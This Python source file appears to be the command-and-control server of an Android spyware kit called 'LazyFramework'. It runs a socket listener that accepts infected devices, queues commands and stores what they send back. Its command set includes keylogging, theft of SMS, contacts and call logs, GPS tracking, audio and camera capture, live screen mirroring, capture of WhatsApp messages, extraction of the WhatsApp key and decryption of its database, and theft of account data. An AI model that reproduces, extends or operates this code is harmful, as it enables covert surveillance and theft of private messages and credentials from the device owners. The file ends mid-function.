#!/usr/bin/env python3
"""
LazyFramework C2 Server - Flask + Socket
Complete with Screen Mirror Support
"""

import socket
import json
import threading
import logging
import datetime
import os
import base64
import glob
import time
from flask import Flask, render_template, request, jsonify, session, send_file
from flask_cors import CORS
import hashlib
from config import C2_HOST, C2_PORT, SECRET_KEY, ADMIN_PASSWORD
from database import init_db, save_agent, save_command, save_result, get_agents, get_commands, get_results, get_stats
import queue
import struct

# ==================== LOGGING ====================
logging.basicConfig(
    level=logging.DEBUG,
    format='%(asctime)s [%(levelname)s] %(message)s',
    handlers=[
        logging.FileHandler('c2.log'),
        logging.StreamHandler()
    ]
)
logger = logging.getLogger(__name__)

# ==================== FLASK APP ====================
app = Flask(__name__)
app.secret_key = SECRET_KEY
CORS(app)

# ==================== GLOBAL STATE ====================
agents = {}
command_queue = queue.Queue()
lock = threading.Lock()

# ==================== AGENT HANDLER ====================
class AgentHandler(threading.Thread):
    def __init__(self, client_socket, client_address):
        super().__init__(daemon=True)
        self.socket = client_socket
        self.address = client_address
        self.agent_id = None
        self.device_info = {}
        self.connected = True
        self.last_seen = datetime.datetime.now()
        self.buffer = ""
        self.mirror_active = False

    def send_command(self, command_data):
        try:
            if isinstance(command_data, dict):
                command_str = json.dumps(command_data)
            else:
                command_str = command_data
            self.socket.sendall((command_str + '\n').encode('utf-8'))
            logger.info(f"📤 Command sent to {self.agent_id}: {command_data}")
            return True
        except Exception as e:
            logger.error(f"❌ Send error: {e}")
            self.connected = False
            return False

    def recv_data(self):
        try:
            data = b''
            self.socket.settimeout(60)
            while True:
                chunk = self.socket.recv(4096)
                if not chunk:
                    return None
                data += chunk
                if b'\n' in data:
                    break
            return data.decode('utf-8', errors='ignore').strip()
        except socket.timeout:
            return None
        except Exception as e:
            logger.error(f"❌ Recv error: {e}")
            return None

    def handle_beacon(self, beacon_data):
        try:
            self.agent_id = beacon_data.get('id')
            self.device_info = {
                'device': beacon_data.get('device'),
                'android': beacon_data.get('android'),
                'manufacturer': beacon_data.get('manufacturer'),
                'timestamp': beacon_data.get('timestamp')
            }
            self.last_seen = datetime.datetime.now()

            save_agent(
                agent_id=self.agent_id,
                device=self.device_info.get('device'),
                android_version=self.device_info.get('android'),
                manufacturer=self.device_info.get('manufacturer'),
                last_seen=self.last_seen
            )

            with lock:
                agents[self.agent_id] = self

            logger.info(f"✅ Agent connected: {self.agent_id} ({self.device_info.get('device')})")
        except Exception as e:
            logger.error(f"❌ Beacon error: {e}")
            import traceback
            traceback.print_exc()

    def handle_response(self, response_data):
        try:
            command = response_data.get('command')
            agent_id = response_data.get('agent_id')
            result = response_data.get('result')
            timestamp = response_data.get('timestamp')
            command_id = response_data.get('command_id')

            # ============ HANDLE SCREEN FRAME ============
            if isinstance(result, dict) and result.get('type') == 'screen_frame':
                self.handle_screen_frame(agent_id, result)
                return

            # ============ HANDLE SCREENSHOT ============
            elif isinstance(result, dict) and result.get('type') == 'screenshot':
                self.handle_screenshot(agent_id, result)
                return

            # ============ HANDLE WHATSAPP MESSAGES ============
            elif isinstance(result, dict) and result.get('type') == 'whatsapp_messages':
                self.handle_whatsapp_messages(agent_id, result)

            # ============ HANDLE WHATSAPP DECRYPT ============
            elif isinstance(result, dict) and result.get('type') == 'whatsapp_decrypted':
                self.handle_whatsapp_decrypt(agent_id, result)

            # ============ HANDLE CAMERA SNAPSHOT ============
            elif isinstance(result, dict) and result.get('type') == 'camera_snapshot':
                self.handle_camera_snapshot(agent_id, result)

            # ============ HANDLE FILE DOWNLOAD ============
            elif isinstance(result, dict) and result.get('type') == 'file_download':
                self.handle_file_download(agent_id, result)

            # ============ HANDLE WHATSAPP BACKUP INFO ============
            elif isinstance(result, dict) and result.get('type') == 'whatsapp_backup_info':
                self.handle_whatsapp_info(agent_id, result)

            # Save to database
            save_result(
                agent_id=agent_id,
                command=command,
                result=json.dumps(result) if isinstance(result, dict) else result,
                command_id=command_id,
                timestamp=timestamp
            )

            self.last_seen = datetime.datetime.now()
            logger.info(f"📥 Result received from {agent_id}: {command}")

        except Exception as e:
            logger.error(f"❌ Response error: {e}")
            import traceback
            traceback.print_exc()

    # ==================== HANDLE SCREEN FRAME ====================
    def handle_screen_frame(self, agent_id, result):
        try:
            frame_data = result.get('data')
            width = result.get('width', 0)
            height = result.get('height', 0)

            if not frame_data:
                logger.warning(f"⚠️ Empty frame data from {agent_id}")
                return

            # Mark mirror as active
            self.mirror_active = True
            logger.info(f"🪞 Mirror ACTIVE for {agent_id}")

            # Decode base64
            image_bytes = base64.b64decode(frame_data)

            # Save to screenshots folder
            os.makedirs('screenshots', exist_ok=True)
            timestamp_str = datetime.datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]
            filename = f"screenshots/{agent_id}_frame_{timestamp_str}.jpg"

            with open(filename, 'wb') as f:
                f.write(image_bytes)

            # Save to latest frame (for live view)
            latest_path = f"screenshots/{agent_id}_latest.jpg"
            with open(latest_path, 'wb') as f:
                f.write(image_bytes)

            logger.debug(f"📸 Frame saved: {filename} ({len(image_bytes)} bytes)")

        except Exception as e:
            logger.error(f"❌ Frame handling error: {e}")

    # ==================== HANDLE SCREENSHOT ====================
    def handle_screenshot(self, agent_id, result):
        try:
            image_data = result.get('image_data')
            if image_data:
                os.makedirs('screenshots', exist_ok=True)
                timestamp_str = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
                filename = f"screenshots/{agent_id}_screenshot_{timestamp_str}.jpg"

                image_bytes = base64.b64decode(image_data)
                with open(filename, 'wb') as f:
                    f.write(image_bytes)

                logger.info(f"✅ Screenshot saved: {filename} ({len(image_bytes)} bytes)")
                result['image_data'] = f"<saved to {filename}>"
                result['file_path'] = filename
        except Exception as e:
            logger.error(f"❌ Screenshot handling error: {e}")

    # ==================== HANDLE WHATSAPP MESSAGES ====================
    def handle_whatsapp_messages(self, agent_id, result):
        messages = result.get('messages', '')
        if messages:
            os.makedirs('whatsapp_messages', exist_ok=True)
            timestamp_str = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
            filename = f"whatsapp_messages/{agent_id}_messages_{timestamp_str}.txt"
            with open(filename, 'w', encoding='utf-8') as f:
                f.write(f"=== WHATSAPP MESSAGES ===\n")
                f.write(f"Agent: {agent_id}\n")
                f.write(f"Time: {datetime.datetime.now().isoformat()}\n")
                f.write(f"{'='*50}\n\n")
                f.write(messages)
            logger.info(f"💬 WhatsApp messages saved: {filename}")
            result['saved_to'] = filename
            result['message_count'] = len(messages.split('\n'))

    # ==================== HANDLE WHATSAPP DECRYPT ====================
    def handle_whatsapp_decrypt(self, agent_id, result):
        decrypted_data = result.get('decrypted_data')
        if decrypted_data:
            os.makedirs('whatsapp_decrypted', exist_ok=True)
            timestamp_str = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
            filename = f"whatsapp_decrypted/{agent_id}_decrypted_{timestamp_str}.db"

            db_bytes = base64.b64decode(decrypted_data)
            with open(filename, 'wb') as f:
                f.write(db_bytes)

            logger.info(f"🔓 WhatsApp decrypted database saved: {filename}")
            result['decrypted_data'] = f"<saved to {filename}>"
            result['file_path'] = filename

            messages_preview = result.get('messages_preview', '')
            if messages_preview:
                txt_filename = filename.replace('.db', '_messages.txt')
                with open(txt_filename, 'w', encoding='utf-8') as f:
                    f.write(messages_preview)
                result['messages_file'] = txt_filename

    # ==================== HANDLE CAMERA SNAPSHOT ====================
    def handle_camera_snapshot(self, agent_id, result):
        image_data = result.get('image_data')
        if image_data:
            os.makedirs('photos', exist_ok=True)
            timestamp_str = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
            filename = f"photos/{agent_id}_snapshot_{timestamp_str}.jpg"
            image_bytes = base64.b64decode(image_data)
            with open(filename, 'wb') as f:
                f.write(image_bytes)
            logger.info(f"📸 Photo saved: {filename}")
            result['image_data'] = f"<saved to {filename}>"
            result['file_path'] = filename

    # ==================== HANDLE FILE DOWNLOAD ====================
    def handle_file_download(self, agent_id, result):
        file_data = result.get('data')
        filename = result.get('filename')
        if file_data and filename:
            os.makedirs('downloads', exist_ok=True)
            save_path = f"downloads/{agent_id}_{filename}"
            file_bytes = base64.b64decode(file_data)
            with open(save_path, 'wb') as f:
                f.write(file_bytes)
            logger.info(f"💾 File downloaded: {save_path}")
            result['data'] = f"<saved to {save_path}>"
            result['file_path'] = save_path

    # ==================== HANDLE WHATSAPP INFO ====================
    def handle_whatsapp_info(self, agent_id, result):
        logger.info(f"📋 WhatsApp backup info received from {agent_id}")
        os.makedirs('whatsapp_info', exist_ok=True)
        filename = f"whatsapp_info/{agent_id}_info_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w') as f:
            json.dump(result, f, indent=2)
        result['saved_to'] = filename

    def run(self):
        try:
            while self.connected:
                data = self.recv_data()
                if data is None:
                    break
                if not data:
                    continue
                try:
                    msg = json.loads(data)
                    msg_type = msg.get('type')
                    if msg_type == 'beacon':
                        self.handle_beacon(msg)
                    elif msg_type == 'response':
                        self.handle_response(msg)
                    elif msg_type == 'PONG':
                        logger.debug(f"🏓 PONG from {self.agent_id}")
                        self.last_seen = datetime.datetime.now()
                    else:
                        logger.warning(f"⚠️ Unknown message type: {msg_type}")
                except json.JSONDecodeError:
                    logger.warning(f"❌ JSON decode error: {data[:100]}")
        except Exception as e:
            logger.error(f"❌ Handler error: {e}")
        finally:
            self.disconnect()

    def disconnect(self):
        try:
            self.connected = False
            self.socket.close()
            if self.agent_id in agents:
                with lock:
                    del agents[self.agent_id]
            logger.info(f"🔌 Agent disconnected: {self.agent_id}")
        except Exception as e:
            logger.error(f"❌ Disconnect error: {e}")

# ==================== SOCKET SERVER ====================
def socket_server():
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        server_socket.bind((C2_HOST, C2_PORT))
        server_socket.listen(10)
        logger.info(f"🚀 Socket server listening on {C2_HOST}:{C2_PORT}")
        while True:
            try:
                client_socket, client_address = server_socket.accept()
                logger.info(f"🔗 New connection from {client_address}")
                handler = AgentHandler(client_socket, client_address)
                handler.start()
            except Exception as e:
                logger.error(f"❌ Accept error: {e}")
                time.sleep(1)
    except Exception as e:
        logger.error(f"❌ Socket server error: {e}")
    finally:
        server_socket.close()

# ==================== COMMAND SENDER ====================
def command_sender():
    while True:
        try:
            pending = get_commands(status='pending', limit=10)
            for cmd in pending:
                agent_id = cmd['agent_id']
                with lock:
                    if agent_id in agents:
                        handler = agents[agent_id]
                        command_data = {
                            'id': cmd['id'],
                            'command': cmd['command'],
                            'timestamp': datetime.datetime.now().isoformat()
                        }
                        if handler.send_command(command_data):
                            save_command(cmd_id=cmd['id'], status='sent')
                        else:
                            logger.warning(f"⚠️ Agent {agent_id} not responding")
            time.sleep(1)
        except Exception as e:
            logger.error(f"❌ Command sender error: {e}")
            time.sleep(5)

# ==================== FLASK ROUTES ====================

@app.route('/')
def index():
    if 'username' not in session:
        return render_template('login.html')
    return render_template('dashboard.html', agents=get_agents())

@app.route('/login', methods=['POST'])
def login():
    data = request.get_json()
    password = data.get('password', '')
    if hashlib.sha256(password.encode()).hexdigest() == hashlib.sha256(ADMIN_PASSWORD.encode()).hexdigest():
        session['username'] = 'admin'
        session.permanent = True
        return jsonify({'status': 'success'})
    return jsonify({'status': 'error', 'message': 'Invalid password'}), 401

@app.route('/logout')
def logout():
    session.clear()
    return jsonify({'status': 'success'})

# ==================== AGENT API ====================
@app.route('/api/agents')
def api_agents():
    agents_list = []
    with lock:
        for agent_id, handler in agents.items():
            agents_list.append({
                'agent_id': agent_id,
                'device': handler.device_info.get('device'),
                'android_version': handler.device_info.get('android'),
                'manufacturer': handler.device_info.get('manufacturer'),
                'last_seen': handler.last_seen.isoformat(),
                'online': handler.connected,
                'mirror_active': handler.mirror_active
            })
    return jsonify(agents_list)

@app.route('/api/agents/<agent_id>')
def api_agent(agent_id):
    with lock:
        if agent_id in agents:
            handler = agents[agent_id]
            return jsonify({
                'agent_id': agent_id,
                'device': handler.device_info.get('device'),
                'android_version': handler.device_info.get('android'),
                'manufacturer': handler.device_info.get('manufacturer'),
                'last_seen': handler.last_seen.isoformat(),
                'online': handler.connected,
                'mirror_active': handler.mirror_active
            })
    return jsonify({'error': 'Agent not found'}), 404

# ==================== COMMAND API ====================
@app.route('/api/command', methods=['POST'])
def api_command():
    data = request.get_json()
    agent_id = data.get('agent_id')
    command = data.get('command')
    if not agent_id or not command:
        return jsonify({'error': 'Missing agent_id or command'}), 400

    cmd_id = save_command(agent_id=agent_id, command=command, status='pending')

    with lock:
        if agent_id in agents:
            handler = agents[agent_id]
            command_data = {
                'id': cmd_id,
                'command': command,
                'timestamp': datetime.datetime.now().isoformat()
            }
            if handler.send_command(command_data):
                save_command(cmd_id=cmd_id, status='sent')
                return jsonify({'status': 'success', 'command_id': cmd_id, 'sent': True})

    return jsonify({'status': 'success', 'command_id': cmd_id, 'sent': False, 'message': 'Pending'})

@app.route('/api/commands/<agent_id>')
def api_commands(agent_id):
    limit = request.args.get('limit', 20, type=int)
    return jsonify(get_commands(agent_id=agent_id, limit=limit))

@app.route('/api/commands/pending')
def api_pending_commands():
    return jsonify(get_commands(status='pending'))

# ==================== RESULTS API ====================
@app.route('/api/results/<agent_id>')
def api_results(agent_id):
    limit = request.args.get('limit', 30, type=int)
    return jsonify(get_results(agent_id=agent_id, limit=limit))

@app.route('/api/results/<agent_id>/<int:result_id>')
def api_result(agent_id, result_id):
    results = get_results(agent_id=agent_id, limit=1)
    for r in results:
        if r['id'] == result_id:
            return jsonify(r)
    return jsonify({'error': 'Result not found'}), 404

# ==================== SCREEN MIRROR API ====================
@app.route('/api/mirror/start/<agent_id>', methods=['POST'])
def api_mirror_start(agent_id):
    """Start screen mirroring"""
    try:
        cmd_id = save_command(agent_id=agent_id, command='SCREEN_START', status='pending')

        with lock:
            if agent_id in agents:
                handler = agents[agent_id]
                command_data = {
                    'id': cmd_id,
                    'command': 'SCREEN_START',
                    'timestamp': datetime.datetime.now().isoformat()
                }
                if handler.send_command(command_data):
                    save_command(cmd_id=cmd_id, status='sent')
                    return jsonify({
                        'status': 'success',
                        'message': 'Mirror start command sent',
                        'command_id': cmd_id,
                        'note': 'User must accept screen recording permission on target device'
                    })

        return jsonify({
            'status': 'pending',
            'message': 'Command queued (agent offline)',
            'command_id': cmd_id
        })

    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/mirror/stop/<agent_id>', methods=['POST'])
def api_mirror_stop(agent_id):
    """Stop screen mirroring"""
    try:
        cmd_id = save_command(agent_id=agent_id, command='SCREEN_STOP', status='pending')

        with lock:
            if agent_id in agents:
                handler = agents[agent_id]
                command_data = {
                    'id': cmd_id,
                    'command': 'SCREEN_STOP',
                    'timestamp': datetime.datetime.now().isoformat()
                }
                if handler.send_command(command_data):
                    save_command(cmd_id=cmd_id, status='sent')
                    handler.mirror_active = False
                    return jsonify({
                        'status': 'success',
                        'message': 'Mirror stopped',
                        'command_id': cmd_id
                    })

        return jsonify({
            'status': 'pending',
            'message': 'Command queued',
            'command_id': cmd_id
        })

    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/mirror/pause/<agent_id>', methods=['POST'])
def api_mirror_pause(agent_id):
    """Pause screen mirroring"""
    try:
        cmd_id = save_command(agent_id=agent_id, command='SCREEN_PAUSE', status='pending')

        with lock:
            if agent_id in agents:
                handler = agents[agent_id]
                command_data = {
                    'id': cmd_id,
                    'command': 'SCREEN_PAUSE',
                    'timestamp': datetime.datetime.now().isoformat()
                }
                if handler.send_command(command_data):
                    save_command(cmd_id=cmd_id, status='sent')
                    return jsonify({
                        'status': 'success',
                        'message': 'Mirror paused',
                        'command_id': cmd_id
                    })

        return jsonify({
            'status': 'pending',
            'message': 'Command queued',
            'command_id': cmd_id
        })

    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/mirror/resume/<agent_id>', methods=['POST'])
def api_mirror_resume(agent_id):
    """Resume screen mirroring"""
    try:
        cmd_id = save_command(agent_id=agent_id, command='SCREEN_RESUME', status='pending')

        with lock:
            if agent_id in agents:
                handler = agents[agent_id]
                command_data = {
                    'id': cmd_id,
                    'command': 'SCREEN_RESUME',
                    'timestamp': datetime.datetime.now().isoformat()
                }
                if handler.send_command(command_data):
                    save_command(cmd_id=cmd_id, status='sent')
                    return jsonify({
                        'status': 'success',
                        'message': 'Mirror resumed',
                        'command_id': cmd_id
                    })

        return jsonify({
            'status': 'pending',
            'message': 'Command queued',
            'command_id': cmd_id
        })

    except Exception as e:
        return jsonify({'error': str(e)}), 500

@app.route('/api/mirror/status/<agent_id>')
def api_mirror_status(agent_id):
    """Check mirror status"""
    try:
        with lock:
            if agent_id in agents:
                handler = agents[agent_id]
                online = handler.connected
                mirror_active = handler.mirror_active
            else:
                online = False
                mirror_active = False

        commands = get_commands(agent_id=agent_id, limit=20)
        mirror_commands = []
        for cmd in commands:
            if cmd['command'] in ['SCREEN_START', 'SCREEN_STOP', 'SCREEN_PAUSE', 'SCREEN_RESUME']:
                mirror_commands.append({
                    'command': cmd['command'],
                    'status': cmd['status'],
                    'created_at': cmd['created_at']
                })

        latest_screenshot = None
        screenshot_dir = 'screenshots'
        if os.path.exists(screenshot_dir):
            pattern = f"{screenshot_dir}/{agent_id}_latest.jpg"
            if os.path.exists(pattern):
                latest_screenshot = f"/api/screenshot/{agent_id}/latest.jpg"

        screenshot_count = 0
        if os.path.exists(screenshot_dir):
            pattern = f"{screenshot_dir}/{agent_id}_frame_*.jpg"
            screenshot_count = len(glob.glob(pattern))

        return jsonify({
            'agent_id': agent_id,
            'online': online,
            'mirror_active': mirror_active,
            'mirror_commands': mirror_commands,
            'latest_screenshot': latest_screenshot,
            'screenshot_count': screenshot_count,
            'timestamp': datetime.datetime.now().isoformat()
        })

    except Exception as e:
        return jsonify({'error': str(e)}), 500

# ==================== SCREENSHOT API ====================
@app.route('/api/screenshots/<agent_id>')
def api_list_screenshots(agent_id):
    """List all screenshots for agent"""
    screenshot_dir = 'screenshots'
    if not os.path.exists(screenshot_dir):
        os.makedirs(screenshot_dir, exist_ok=True)
        return jsonify({'screenshots': []})

    pattern = f"{screenshot_dir}/{agent_id}_frame_*.jpg"
    files = glob.glob(pattern)

    pattern2 = f"{screenshot_dir}/{agent_id}_screenshot_*.jpg"
    files.extend(glob.glob(pattern2))

    screenshots = []
    for f in sorted(files, key=os.path.getmtime, reverse=True):
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        modified = datetime.datetime.fromtimestamp(os.path.getmtime(f)).isoformat()
        screenshots.append({
            'filename': filename,
            'size': size,
            'size_formatted': format_file_size(size),
            'modified': modified,
            'url': f'/api/screenshot/{agent_id}/{filename}',
            'thumbnail': f'/api/screenshot/{agent_id}/{filename}?thumb=true'
        })

    return jsonify({
        'agent_id': agent_id,
        'count': len(screenshots),
        'screenshots': screenshots
    })

@app.route('/api/screenshot/<agent_id>/<filename>')
def api_get_screenshot(agent_id, filename):
    """Get screenshot file"""
    screenshot_dir = 'screenshots'
    if not os.path.exists(screenshot_dir):
        return jsonify({'error': 'No screenshots'}), 404

    if filename == 'latest.jpg':
        full_path = os.path.join(screenshot_dir, f"{agent_id}_latest.jpg")
        if os.path.exists(full_path):
            return send_file(full_path, mimetype='image/jpeg')
        return jsonify({'error': 'No latest screenshot'}), 404

    full_path = os.path.join(screenshot_dir, filename)
    if os.path.exists(full_path):
        return send_file(full_path, mimetype='image/jpeg')

    for f in os.listdir(screenshot_dir):
        if f.startswith(agent_id) and filename in f:
            return send_file(os.path.join(screenshot_dir, f), mimetype='image/jpeg')

    return jsonify({'error': 'Screenshot not found'}), 404

# ==================== PHOTO API ====================
@app.route('/api/photos/<agent_id>')
def api_list_photos(agent_id):
    photo_dir = 'photos'
    if not os.path.exists(photo_dir):
        return jsonify({'photos': []})
    pattern = f"{photo_dir}/{agent_id}_snapshot_*.jpg"
    files = glob.glob(pattern)
    photos = []
    for f in files:
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        modified = datetime.datetime.fromtimestamp(os.path.getmtime(f)).isoformat()
        photos.append({
            'filename': filename,
            'size': size,
            'size_formatted': format_file_size(size),
            'modified': modified,
            'url': f'/api/photo/{agent_id}/{filename}'
        })
    return jsonify({'agent_id': agent_id, 'count': len(photos), 'photos': photos})

@app.route('/api/photo/<agent_id>/<filename>')
def api_get_photo(agent_id, filename):
    photo_dir = 'photos'
    if not os.path.exists(photo_dir):
        return jsonify({'error': 'No photos'}), 404
    full_path = os.path.join(photo_dir, filename)
    if os.path.exists(full_path):
        return send_file(full_path, mimetype='image/jpeg')
    for f in os.listdir(photo_dir):
        if f.startswith(agent_id) and filename in f:
            return send_file(os.path.join(photo_dir, f), mimetype='image/jpeg')
    return jsonify({'error': 'Photo not found'}), 404

# ==================== WHATSAPP API ====================
@app.route('/api/whatsapp/<agent_id>')
def api_list_whatsapp(agent_id):
    msg_dir = 'whatsapp_messages'
    if not os.path.exists(msg_dir):
        return jsonify({'messages': []})
    pattern = f"{msg_dir}/{agent_id}_messages_*.txt"
    files = glob.glob(pattern)
    messages = []
    for f in sorted(files, reverse=True)[:20]:
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        modified = datetime.datetime.fromtimestamp(os.path.getmtime(f)).isoformat()
        content = ""
        try:
            with open(f, 'r', encoding='utf-8') as file:
                lines = file.readlines()
                content = ''.join(lines[:100])
                if len(lines) > 100:
                    content += f"\n... and {len(lines) - 100} more lines"
        except:
            content = "Error reading file"
        messages.append({
            'filename': filename,
            'size': size,
            'size_formatted': format_file_size(size),
            'modified': modified,
            'preview': content,
            'url': f'/api/whatsapp_file/{agent_id}/{filename}'
        })
    return jsonify({'agent_id': agent_id, 'count': len(messages), 'messages': messages})

@app.route('/api/whatsapp_file/<agent_id>/<filename>')
def api_get_whatsapp_file(agent_id, filename):
    filepath = f"whatsapp_messages/{filename}"
    if os.path.exists(filepath):
        return send_file(filepath, as_attachment=True)
    return jsonify({'error': 'File not found'}), 404

# ==================== WHATSAPP DECRYPT API ====================
@app.route('/api/whatsapp_decrypt/<agent_id>', methods=['POST'])
def api_whatsapp_decrypt(agent_id):
    data = request.get_json()
    action = data.get('action', 'info')

    command_map = {
        'info': 'WA_BACKUP_INFO',
        'extract_key': 'WA_EXTRACT_KEY',
        'decrypt': 'WA_DECRYPT_DB'
    }

    command = command_map.get(action, 'WA_BACKUP_INFO')

    cmd_id = save_command(agent_id=agent_id, command=command, status='pending')

    with lock:
        if agent_id in agents:
            handler = agents[agent_id]
            command_data = {
                'id': cmd_id,
                'command': command,
                'timestamp': datetime.datetime.now().isoformat()
            }
            if handler.send_command(command_data):
                save_command(cmd_id=cmd_id, status='sent')
                return jsonify({'status': 'success', 'command_id': cmd_id, 'sent': True})

    return jsonify({'status': 'success', 'command_id': cmd_id, 'sent': False, 'message': 'Pending'})

@app.route('/api/whatsapp_decrypted/<agent_id>')
def api_whatsapp_decrypted(agent_id):
    decrypted_dir = 'whatsapp_decrypted'
    if not os.path.exists(decrypted_dir):
        return jsonify({'decrypted': []})
    pattern = f"{decrypted_dir}/{agent_id}_decrypted_*.db"
    files = glob.glob(pattern)
    decrypted = []
    for f in sorted(files, reverse=True):
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        modified = datetime.datetime.fromtimestamp(os.path.getmtime(f)).isoformat()
        txt_file = f.replace('.db', '_messages.txt')
        messages_preview = ""
        if os.path.exists(txt_file):
            with open(txt_file, 'r', encoding='utf-8') as tf:
                lines = tf.readlines()
                messages_preview = ''.join(lines[:50])
                if len(lines) > 50:
                    messages_preview += f"\n... and {len(lines) - 50} more lines"
        decrypted.append({
            'filename': filename,
            'size': size,
            'size_formatted': format_file_size(size),
            'modified': modified,
            'preview': messages_preview,
            'url': f'/api/whatsapp_decrypted_file/{agent_id}/{filename}',
            'messages_url': f'/api/whatsapp_decrypted_messages/{agent_id}/{filename.replace(".db", "_messages.txt")}'
        })
    return jsonify({'agent_id': agent_id, 'count': len(decrypted), 'decrypted': decrypted})

@app.route('/api/whatsapp_decrypted_file/<agent_id>/<filename>')
def api_get_whatsapp_decrypted_file(agent_id, filename):
    filepath = f"whatsapp_decrypted/{filename}"
    if os.path.exists(filepath):
        return send_file(filepath, as_attachment=True)
    return jsonify({'error': 'File not found'}), 404

@app.route('/api/whatsapp_decrypted_messages/<agent_id>/<filename>')
def api_get_whatsapp_decrypted_messages(agent_id, filename):
    filepath = f"whatsapp_decrypted/{filename}"
    if os.path.exists(filepath):
        return send_file(filepath, as_attachment=True)
    return jsonify({'error': 'File not found'}), 404

@app.route('/api/whatsapp_info/<agent_id>')
def api_whatsapp_info(agent_id):
    info_dir = 'whatsapp_info'
    if not os.path.exists(info_dir):
        return jsonify({'info': []})
    pattern = f"{info_dir}/{agent_id}_info_*.json"
    files = glob.glob(pattern)
    info_list = []
    for f in sorted(files, reverse=True):
        filename = os.path.basename(f)
        size = os.path.getsize(f)
        modified = datetime.datetime.fromtimestamp(os.path.getmtime(f)).isoformat()
        try:
            with open(f, 'r') as file:
                data = json.load(file)
                info_list.append({
                    'filename': filename,
                    'size': size,
                    'size_formatted': format_file_size(size),
                    'modified': modified,
                    'data': data,
                    'url': f'/api/whatsapp_info_file/{agent_id}/{filename}'
                })
        except:
            pass
    return jsonify({'agent_id': agent_id, 'count': len(info_list), 'info': info_list})

@app.route('/api/whatsapp_info_file/<agent_id>/<filename>')
def api_get_whatsapp_info_file(agent_id, filename):
    filepath = f"whatsapp_info/{filename}"
    if os.path.exists(filepath):
        return send_file(filepath, as_attachment=True)
    return jsonify({'error': 'File not found'}), 404

# ==================== STATUS API ====================
@app.route('/api/status')
def api_status():
    with lock:
        agent_count = len(agents)
    stats = get_stats()

    storage_mb = 0
    for folder in ['photos', 'screenshots', 'downloads', 'whatsapp_messages', 'whatsapp_decrypted', 'whatsapp_info']:
        if os.path.exists(folder):
            for root, dirs, files in os.walk(folder):
                for f in files:
                    filepath = os.path.join(root, f)
                    storage_mb += os.path.getsize(filepath) / (1024 * 1024)

    screenshot_count = 0
    if os.path.exists('screenshots'):
        screenshot_count = len(glob.glob('screenshots/*_frame_*.jpg'))

    return jsonify({
        'status': 'online',
        'agents_connected': agent_count,
        'pending_commands': stats.get('pending_commands', 0),
        'total_results': stats.get('results', 0),
        'storage_mb': storage_mb,
        'screenshot_count': screenshot_count,
        'timestamp': datetime.datetime.now().isoformat()
    })

@app.route('/api/stats')
def api_stats():
    stats = get_stats()
    file_counts = {}
    for folder in ['photos', 'screenshots', 'downloads', 'whatsapp_messages', 'whatsapp_decrypted', 'whatsapp_info']:
        count = 0
        size = 0
        if os.path.exists(folder):
            for root, dirs, files in os.walk(folder):
                count += len(files)
                for f in files:
                    size += os.path.getsize(os.path.join(root, f))
        file_counts[folder] = {'count': count, 'size': size, 'size_formatted': format_file_size(size)}

    return jsonify({
        'database': stats,
        'files': file_counts,
        'total_storage_mb': sum([f['size'] for f in file_counts.values()]) / (1024 * 1024)
    })

# ==================== HELP ====================
@app.route('/api/help')
def api_help():
    commands = [
        "GET_DEVICE_INFO - Get device information",
        "GET_LOCATION - Get GPS location",
        "GET_CLIPBOARD - Get clipboard content",
        "GET_INSTALLED_APPS - List installed apps",
        "GET_CONTACTS - Get contacts (100)",
        "GET_SMS - Get SMS (50)",
        "GET_CALL_LOGS - Get call logs (50)",
        "GET_GALLERY - Get recent photos (50)",
        "GET_FILES_LIST - List files in /sdcard",
        "RECORD_AUDIO - Record audio (30s)",
        "STOP_RECORDING - Stop recording",
        "KEYLOG_START - Start keylogger",
        "KEYLOG_STOP - Stop keylogger",
        "KEYLOG_DUMP - Get keylogs",
        "SCREEN_START - Start screen mirror",
        "SCREEN_STOP - Stop screen mirror",
        "SCREEN_PAUSE - Pause screen mirror",
        "SCREEN_RESUME - Resume screen mirror",
        "SCREEN_INFO - Get screen info",
        "WA_INFO - Get WhatsApp info",
        "WA_CONTACTS - Get WhatsApp contacts",
        "WA_CAPTURE_START - Start WhatsApp message capture",
        "WA_CAPTURE_STOP - Stop WhatsApp message capture",
        "WA_CAPTURE_DUMP - Get captured WhatsApp messages",
        "WA_CAPTURE_STATS - Get capture statistics",
        "WA_CAPTURE_CLEAR - Clear captured messages",
        "WA_BACKUP_INFO - Get WhatsApp backup info",
        "WA_EXTRACT_KEY - Extract WhatsApp encryption key",
        "WA_DECRYPT_DB - Decrypt WhatsApp database",
        "GET_ACCOUNTS - Get device accounts",
        "GET_GOOGLE_ACCOUNTS - Get Google accounts",
        "CAMERA_SNAPSHOT - Take photo with camera",
        "SCREENSHOT - Capture screen (single)",
        "SET_WALLPAPER <URL/base64> - Set wallpaper",
        "SHOW_TOAST - Show toast message",
        "HELP - Show this help"
    ]
    return jsonify({'commands': commands, 'count': len(commands)})

# ==================== CLEANUP ====================
@app.route('/api/cleanup', methods=['POST'])
def api_cleanup():
    data = request.get_json()
    days = data.get('days', 30)

    from database import delete_old_results
    delete_old_results(days=days)

    deleted_files = 0
    for folder in ['photos', 'screenshots', 'downloads', 'whatsapp_messages', 'whatsapp_decrypted', 'whatsapp_info']:
        if os.path.exists(folder):
            now = datetime.datetime.now()
            for root, dirs, files in os.walk(folder):
                for f in files:
                    filepath = os.path.join(root, f)
                    mtime = datetime.datetime.fromtimestamp(os.path.getmtime(filepath))
                    if (now - mtime).days > days:
                        try:
                            os.remove(filepath)
                            deleted_files += 1
                        except:
                            pass

    return jsonify({
        'status': 'success',
        'message': f'Cleaned up files older than {days} days',
        'deleted_files': deleted_files
    })

# ==================== HELPER FUNCTIONS ====================
def format_file_size(size):
    if size <= 0:
        return "0 B"
    units = ["B", "KB", "MB", "GB"]
